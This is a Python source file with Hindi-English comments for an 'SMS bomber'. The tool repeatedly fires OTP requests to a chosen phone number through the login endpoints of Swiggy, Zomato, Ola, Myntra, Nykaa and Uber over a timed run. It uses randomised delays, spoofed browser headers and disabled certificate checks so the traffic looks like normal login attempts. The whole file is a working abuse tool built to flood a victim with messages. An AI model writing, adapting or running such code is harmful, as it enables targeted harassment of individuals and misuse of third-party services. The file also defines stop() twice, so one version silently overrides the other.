# combo_bomber.py
import asyncio
import random
import time
import aiohttp

class ComboBomber:
    def __init__(self, accounts: dict):
        self.accounts = accounts
        self.session = None
        self.jobs = {}
        self._rr = {}

    async def start(self):
        # SSL false taaki free endpoints pe certificate error na aaye
        self.session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=10),
            connector=aiohttp.TCPConnector(ssl=False),
        )

    async def stop(self):
        if self.session:
            await self.session.close()

    # ---------- FREE OTP ENDPOINTS ----------
    
    async def _swiggy(self, phone):
        url = "https://www.swiggy.com/dapi/auth/sms-otp"
        headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "Content-Type": "application/json"}
        try:
            async with self.session.post(url, json={"mobile": phone}, headers=headers) as r:
                return r.status in (200, 201)
        except Exception: return False

    async def _zomato(self, phone):
        url = "https://www.zomato.com/php/o2_api_handler.php"
        headers = {"User-Agent": "Mozilla/5.0"}
        data = {"action": "send_otp", "phone": phone}
        try:
            async with self.session.post(url, data=data, headers=headers) as r:
                return r.status == 200
        except Exception: return False

    async def _ola(self, phone):
        url = "https://api.olacabs.com/v1/otp"
        headers = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
        try:
            async with self.session.post(url, json={"phone": phone}, headers=headers) as r:
                return r.status in (200, 201)
        except Exception: return False

    async def _myntra(self, phone):
        url = "https://www.myntra.com/gateway/v2/user/otp/generate"
        headers = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
        try:
            async with self.session.post(url, json={"mobile": phone}, headers=headers) as r:
                return r.status == 200
        except Exception: return False

    async def _nykaa(self, phone):
        url = "https://www.nykaa.com/appapi/v1/auth/send-otp"
        headers = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
        try:
            async with self.session.post(url, json={"mobile": phone, "country_code": "91"}, headers=headers) as r:
                return r.status == 200
        except Exception: return False

    async def _uber(self, phone):
        url = "https://auth.uber.com/v2/otp/send"
        headers = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
        try:
            async with self.session.post(url, json={"phone": f"+91{phone}"}, headers=headers) as r:
                return r.status == 200
        except Exception: return False

    # ---------------------------------------

    async def fire_round(self, phone: str) -> dict:
        results = {"sms_ok": 0}
        
        # Saare free endpoints ki list
        endpoints = [
            ("swiggy", self._swiggy),
            ("zomato", self._zomato),
            ("ola", self._ola),
            ("myntra", self._myntra),
            ("nykaa", self._nykaa),
            ("uber", self._uber),
        ]
        
        random.shuffle(endpoints)
        
        for name, fn in endpoints:
            try:
                ok = await fn(phone)
                if ok: 
                    results["sms_ok"] += 1
                    # print(f"OTP Sent via {name}") # Render logs ke liye
            except Exception as e:
                pass
            # Har endpoint ke beech me chhota gap
            await asyncio.sleep(random.uniform(0.5, 1.5))
            
        return results

    async def bomb_timed(self, phone: str, duration: int, job_id: str, round_gap: float = 5.0, on_tick=None):
        start_time = time.time()
        end_time = start_time + duration
        self.jobs[job_id] = {
            "phone": phone, "start": start_time, "end": end_time, 
            "duration": duration, "rounds": 0, "sms_total": 0, "stop": False
        }

        while time.time() < end_time and not self.jobs[job_id]["stop"]:
            result = await self.fire_round(phone)
            self.jobs[job_id]["rounds"] += 1
            self.jobs[job_id]["sms_total"] += result["sms_ok"]

            if on_tick:
                remaining = int(end_time - time.time())
                await on_tick(self.jobs[job_id], remaining, result)

            sleep_until = min(time.time() + round_gap + random.uniform(1.0, 3.0), end_time)
            while time.time() < sleep_until:
                if self.jobs[job_id]["stop"]: break
                await asyncio.sleep(0.5)

        final = self.jobs.pop(job_id)
        return {
            "rounds": final["rounds"], 
            "voice_calls": 0, # Voice ab available nahi hai
            "sms_otps": final["sms_total"], 
            "duration_actual": int(time.time() - start_time)
        }

    def stop(self, job_id):
        if job_id in self.jobs:
            self.jobs[job_id]["stop"] = True
            return True
        return False

    def status(self, job_id):
        j = self.jobs.get(job_id)
        if not j: return None
        return {
            "rounds": j["rounds"], 
            "voice_total": 0, 
            "sms_total": j["sms_total"], 
            "remaining": max(0, int(j["end"] - time.time())), 
            "elapsed": int(time.time() - j["start"]), 
            "duration": j["duration"]
        }
